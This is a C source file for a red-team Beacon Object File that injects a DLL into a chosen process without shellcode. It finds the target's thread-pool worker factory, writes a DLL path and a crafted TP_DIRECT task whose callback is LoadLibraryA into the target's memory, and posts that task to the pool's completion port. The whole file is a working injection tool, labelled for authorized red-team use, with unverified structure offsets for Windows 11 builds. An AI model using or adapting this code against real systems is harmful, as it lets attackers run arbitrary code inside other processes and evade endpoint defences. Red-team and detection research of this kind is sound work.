/* dllparty.c — remote, shellcode-less DLL injection via thread-pool TP_DIRECT.
 *
 * The remote slice of the PoolParty tradecraft that bof-src/poolexec deliberately
 * leaves as a catalog pointer. Instead of spawning a thread in the target
 * (CreateRemoteThread) or hijacking one (QueueUserAPC / SetThreadContext), it
 * makes an EXISTING thread-pool worker call LoadLibraryA on an attacker-supplied
 * DLL path, by posting a crafted IO-completion TP_DIRECT task to the target's
 * thread-pool completion port:
 *
 *   1. NtQuerySystemInformation(SystemHandleInformation) + NtQueryObject(
 *      ObjectTypesInformation) -> the "TpWorkerFactory" object-type index.
 *   2. Find a handle owned by the target PID whose type == that index; duplicate it.
 *   3. NtQueryInformationWorkerFactory(Basic) -> StartParameter = remote TP_POOL.
 *   4. ReadProcessMemory the TP_POOL prefix -> IO-completion port + worker list
 *      (offsets are version-bucketed; see g_pool_layouts / RtlGetNtVersionNumbers).
 *   5. VirtualAllocEx + WriteProcessMemory the DLL path and a TP_DIRECT whose
 *      .Callback = LoadLibraryA.
 *   6. DuplicateHandle the completion port locally, then
 *      NtSetIoCompletion(port, KeyContext = remote TP_DIRECT, ...) — a pool worker
 *      dequeues it and calls LoadLibraryA(dllPath).
 *
 * CLEAN-ROOM. Written from the published technique description (DLLParty, the
 * PoolParty TP_DIRECT variant); no third-party source copied. The exact TP_POOL /
 * TP_DIRECT field offsets and the worker-side argument marshalling are
 * UNDOCUMENTED and version-sensitive — this object is compile-/symbol-verified on
 * the arm64/darwin dev host, NOT detonated. See README.md "Rest-gaps".
 *
 * Args (BeaconDataParse):  <pid:int>  <dllPath:string>  [buildOverride:int]
 *   buildOverride: force a g_pool_layouts bucket by OS build number when the live
 *   build is not in the table (0 / omitted = auto-detect via RtlGetNtVersionNumbers).
 *
 * Windows-x64 only. AUTHORIZED RED-TEAM USE ONLY. Detection: README.md.
 */
#include "bofdefs.h"

#ifdef _WIN32

/* ---- version-bucketed TP_POOL prefix offsets (Extension E3) --------------- *
 * CompletionPort / WorkerListHead inside FULL_TP_POOL move across builds. The
 * 19041-series offsets (CompletionPort @ 0x40, WorkerListHead @ 0x60) are the
 * ones derived from the public reference; the Win11 rows carry the SAME prefix
 * offsets as OBSERVED-equal but are flagged VERIFY — do not trust blind on a
 * build you have not confirmed. Unknown build + no override => refuse (no guess).*/
typedef struct {
    u32 build;          /* OS build number (RtlGetNtVersionNumbers)            */
    u32 compPortOff;    /* offset of CompletionPort (HANDLE) in TP_POOL        */
    u32 workerListOff;  /* offset of WorkerListHead  (LIST_ENTRY) in TP_POOL   */
    u8  verified;       /* 1 = from the public reference; 0 = assumed, VERIFY  */
} tp_pool_layout;

static const tp_pool_layout g_pool_layouts[] = {
    { 19041, 0x40, 0x60, 1 },  /* Win10 20H1                 (reference)        */
    { 19042, 0x40, 0x60, 1 },  /* Win10 20H2                                   */
    { 19043, 0x40, 0x60, 1 },  /* Win10 21H1                                   */
    { 19044, 0x40, 0x60, 1 },  /* Win10 21H2                                   */
    { 19045, 0x40, 0x60, 1 },  /* Win10 22H2                                   */
    { 22621, 0x40, 0x60, 0 },  /* Win11 22H2  — assumed-equal, VERIFY          */
    { 22631, 0x40, 0x60, 0 },  /* Win11 23H2  — assumed-equal, VERIFY          */
    { 26100, 0x40, 0x60, 0 },  /* Win11 24H2  — assumed-equal, VERIFY          */
};

/* ---- undocumented thread-pool task structs (reconstructed) ---------------- */
typedef struct _TP_TASK_CALLBACKS {
    PVOID ExecuteCallback;   /* 0x00 */
    PVOID Unposted;          /* 0x08 */
} TP_TASK_CALLBACKS;

typedef struct _TP_TASK {
    TP_TASK_CALLBACKS *Callbacks; /* 0x00 */
    u32   NumaNode;               /* 0x08 */
    u8    IdealProcessor;         /* 0x0C */
    u8    _pad[3];
    LIST_ENTRY ListEntry;         /* 0x10 */
} TP_TASK;

typedef struct _TP_DIRECT {
    TP_TASK    Task;              /* 0x00 */
    u64        Lock;              /* 0x20 */
    LIST_ENTRY IoCompletionInformationList; /* 0x28 */
    PVOID      Callback;          /* 0x38  <- the worker invokes this           */
    u32        Count;             /* 0x40 */
} TP_DIRECT;

#define ALIGN_UP(x, a) (((x) + (a) - 1) & ~((u64)(a) - 1))

static void zero(void *p, u64 n) { for (u64 i = 0; i < n; i++) ((u8 *)p)[i] = 0; }

/* ASCII-vs-wide compare of a UNICODE_STRING against a C string (type names are
 * pure ASCII), length-exact. buf is a remote-safe local pointer (TypeName.Buffer
 * is valid in our address space — NtQueryObject fills our buffer). */
static int uni_eq_ascii(const UNICODE_STRING *u, const char *s) {
    u32 n = u->Length / 2;                   /* wide chars                       */
    for (u32 i = 0; i < n; i++) {
        if (s[i] == 0) return 0;
        if (((u16 *)u->Buffer)[i] != (u16)(u8)s[i]) return 0;
    }
    return s[n] == 0;
}

/* Grow-and-retry wrapper around an NtQuery* that returns STATUS_INFO_LENGTH_MISMATCH. */
static PVOID query_grow(int which, HANDLE h, ULONG cls, u32 *outLen) {
    PVOID heap = KERNEL32$GetProcessHeap();
    ULONG len = 0x10000;
    for (int tries = 0; tries < 8; tries++) {
        PVOID buf = KERNEL32$HeapAlloc(heap, 0, len);
        if (!buf) return 0;
        ULONG ret = 0;
        NTSTATUS st = (which == 0)
            ? NTDLL$NtQuerySystemInformation(cls, buf, len, &ret)
            : NTDLL$NtQueryObject(h, cls, buf, len, &ret);
        if (NT_SUCCESS(st)) { if (outLen) *outLen = len; return buf; }
        KERNEL32$HeapFree(heap, 0, buf);
        if (st != STATUS_INFO_LENGTH_MISMATCH) return 0;
        len = (ret > len) ? (ret + 0x4000) : (len * 2);
    }
    return 0;
}

/* Find the object-type index for "TpWorkerFactory". 0xFFFFFFFF on failure. */
static u32 worker_factory_type_index(void) {
    u32 len = 0;
    PVOID buf = query_grow(1, (HANDLE)0, ObjectTypesInformation, &len);
    if (!buf) return 0xFFFFFFFF;
    OBJECT_TYPES_INFORMATION *types = (OBJECT_TYPES_INFORMATION *)buf;
    u8 *p = (u8 *)buf + ALIGN_UP(sizeof(OBJECT_TYPES_INFORMATION), sizeof(void *));
    u32 idx = 0xFFFFFFFF;
    for (u32 i = 0; i < types->NumberOfTypes; i++) {
        OBJECT_TYPE_INFORMATION *t = (OBJECT_TYPE_INFORMATION *)p;
        if (uni_eq_ascii(&t->TypeName, "TpWorkerFactory")) { idx = t->TypeIndex; break; }
        p = (u8 *)(t + 1) + ALIGN_UP(t->TypeName.MaximumLength, sizeof(void *));
    }
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, buf);
    return idx;
}

/* Select the TP_POOL offset bucket for the running (or overridden) build. */
static const tp_pool_layout *select_layout(u32 override) {
    u32 build = override;
    if (build == 0) {
        ULONG maj = 0, min = 0, b = 0;
        NTDLL$RtlGetNtVersionNumbers(&maj, &min, &b);
        build = b & ~0xF0000000u;            /* strip the checked/debug flags    */
    }
    for (u32 i = 0; i < sizeof(g_pool_layouts) / sizeof(g_pool_layouts[0]); i++) {
        if (g_pool_layouts[i].build == build) return &g_pool_layouts[i];
    }
    return 0;
}

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    int   pid     = BeaconDataInt(&parser);
    int   pathLen = 0;
    char *dllPath = BeaconDataExtract(&parser, &pathLen);
    int   buildOv = BeaconDataInt(&parser);   /* 0 if omitted                    */

    if (pid <= 0 || !dllPath || pathLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "usage: dllparty <pid> <dllPath> [buildOverride]");
        return;
    }

    const tp_pool_layout *lay = select_layout((u32)buildOv);
    if (!lay) {
        BeaconPrintf(CALLBACK_ERROR,
            "no TP_POOL offset bucket for this build — pass a verified buildOverride; refusing to guess");
        return;
    }
    if (!lay->verified) {
        BeaconPrintf(CALLBACK_ERROR,
            "build %lu offsets are ASSUMED (not reference-verified) — confirm TP_POOL layout before trusting",
            (unsigned long)lay->build);
    }

    u32 wfIdx = worker_factory_type_index();
    if (wfIdx == 0xFFFFFFFF) {
        BeaconPrintf(CALLBACK_ERROR, "could not resolve the TpWorkerFactory object-type index");
        return;
    }

    /* Enumerate system handles; find a worker-factory handle owned by the PID. */
    PVOID shBuf = query_grow(0, (HANDLE)0, SystemHandleInformation, 0);
    if (!shBuf) { BeaconPrintf(CALLBACK_ERROR, "NtQuerySystemInformation(handles) failed"); return; }
    SYSTEM_HANDLE_INFORMATION *sh = (SYSTEM_HANDLE_INFORMATION *)shBuf;

    HANDLE hTarget = KERNEL32$OpenProcess(PROCESS_ALL_ACCESS_LITE, 0, (DWORD)pid);
    if (!hTarget) {
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, shBuf);
        BeaconPrintf(CALLBACK_ERROR, "OpenProcess(%d) failed (err=%lu) — need dup/vm rights", pid, KERNEL32$GetLastError());
        return;
    }

    HANDLE hWF = (HANDLE)0;
    HANDLE me  = KERNEL32$GetCurrentProcess();
    for (ULONG i = 0; i < sh->NumberOfHandles; i++) {
        SYSTEM_HANDLE_TABLE_ENTRY_INFO *e = &sh->Handles[i];
        if (e->UniqueProcessId != (USHORT)pid) continue;
        if (e->ObjectTypeIndex != (UCHAR)wfIdx) continue;
        HANDLE dup = (HANDLE)0;
        if (KERNEL32$DuplicateHandle(hTarget, (HANDLE)(u64)e->HandleValue, me, &dup,
                                     0, 0, DUPLICATE_SAME_ACCESS) && dup) {
            hWF = dup;
            break;
        }
    }
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, shBuf);
    if (!hWF) {
        KERNEL32$CloseHandle(hTarget);
        BeaconPrintf(CALLBACK_ERROR, "no duplicable TpWorkerFactory handle in pid %d (no live thread pool?)", pid);
        return;
    }

    /* StartParameter = remote TP_POOL pointer. */
    WORKER_FACTORY_BASIC_INFORMATION wfbi;
    zero(&wfbi, sizeof(wfbi));
    ULONG retLen = 0;
    NTSTATUS st = NTDLL$NtQueryInformationWorkerFactory(hWF, WorkerFactoryBasicInformation,
                                                        &wfbi, sizeof(wfbi), &retLen);
    KERNEL32$CloseHandle(hWF);
    if (!NT_SUCCESS(st) || !wfbi.StartParameter) {
        KERNEL32$CloseHandle(hTarget);
        BeaconPrintf(CALLBACK_ERROR, "NtQueryInformationWorkerFactory failed (0x%lx)", (unsigned long)st);
        return;
    }
    PVOID remotePool = wfbi.StartParameter;

    /* Read the TP_POOL prefix: the IO-completion port lives at compPortOff. */
    SIZE_T got = 0;
    HANDLE remoteIoc = (HANDLE)0;
    if (!KERNEL32$ReadProcessMemory(hTarget, (u8 *)remotePool + lay->compPortOff,
                                    &remoteIoc, sizeof(remoteIoc), &got) || !remoteIoc) {
        KERNEL32$CloseHandle(hTarget);
        BeaconPrintf(CALLBACK_ERROR, "RPM TP_POOL.CompletionPort @+0x%x failed", lay->compPortOff);
        return;
    }

    /* Stage the DLL path and a TP_DIRECT(Callback=LoadLibraryA) in the target. */
    PVOID k32 = KERNEL32$GetModuleHandleA("kernel32.dll");
    PVOID pLoadLib = k32 ? KERNEL32$GetProcAddress(k32, "LoadLibraryA") : 0;
    if (!pLoadLib) {
        KERNEL32$CloseHandle(hTarget);
        BeaconPrintf(CALLBACK_ERROR, "resolve LoadLibraryA failed");
        return;
    }

    PVOID remotePath = KERNEL32$VirtualAllocEx(hTarget, 0, (SIZE_T)pathLen + 1,
                                               MEM_COMMIT_RESERVE, PAGE_READWRITE);
    PVOID remoteTask = KERNEL32$VirtualAllocEx(hTarget, 0, sizeof(TP_DIRECT),
                                               MEM_COMMIT_RESERVE, PAGE_READWRITE);
    if (!remotePath || !remoteTask) {
        KERNEL32$CloseHandle(hTarget);
        BeaconPrintf(CALLBACK_ERROR, "VirtualAllocEx failed (err=%lu)", KERNEL32$GetLastError());
        return;
    }
    if (!KERNEL32$WriteProcessMemory(hTarget, remotePath, dllPath, (SIZE_T)pathLen + 1, &got)) {
        KERNEL32$CloseHandle(hTarget);
        BeaconPrintf(CALLBACK_ERROR, "WPM dll path failed"); return;
    }

    TP_DIRECT direct;
    zero(&direct, sizeof(direct));
    direct.Callback = pLoadLib;                 /* the worker will call this      */
    /* Self-referential IO-completion list (empty), as a live TP_DIRECT expects.  */
    direct.IoCompletionInformationList.Flink =
        (LIST_ENTRY *)((u8 *)remoteTask + ((u8 *)&direct.IoCompletionInformationList - (u8 *)&direct));
    direct.IoCompletionInformationList.Blink = direct.IoCompletionInformationList.Flink;
    if (!KERNEL32$WriteProcessMemory(hTarget, remoteTask, &direct, sizeof(direct), &got)) {
        KERNEL32$CloseHandle(hTarget);
        BeaconPrintf(CALLBACK_ERROR, "WPM TP_DIRECT failed"); return;
    }

    /* Duplicate the completion port locally so we can post to it. */
    HANDLE localIoc = (HANDLE)0;
    if (!KERNEL32$DuplicateHandle(hTarget, remoteIoc, me, &localIoc,
                                  0, 0, DUPLICATE_SAME_ACCESS) || !localIoc) {
        KERNEL32$CloseHandle(hTarget);
        BeaconPrintf(CALLBACK_ERROR, "DuplicateHandle(IoCompletionPort) failed (err=%lu)", KERNEL32$GetLastError());
        return;
    }

    /* Post it: KeyContext = remote TP_DIRECT, ApcContext = remote path. A pool
     * worker dequeues the packet, treats KeyContext as a direct task, and invokes
     * TP_DIRECT.Callback == LoadLibraryA. (The precise register the DLL path lands
     * in is the version-sensitive, undetonated glue — see README rest-gaps.) */
    st = NTDLL$NtSetIoCompletion(localIoc, remoteTask, remotePath, 0, (u64)pathLen);
    KERNEL32$CloseHandle(localIoc);
    KERNEL32$CloseHandle(hTarget);

    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "NtSetIoCompletion failed (0x%lx)", (unsigned long)st);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "posted TP_DIRECT to pid %d (pool=0x%p, iocp@+0x%x) — a pool worker should LoadLibraryA(\"%s\")",
        pid, remotePool, lay->compPortOff, dllPath);
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
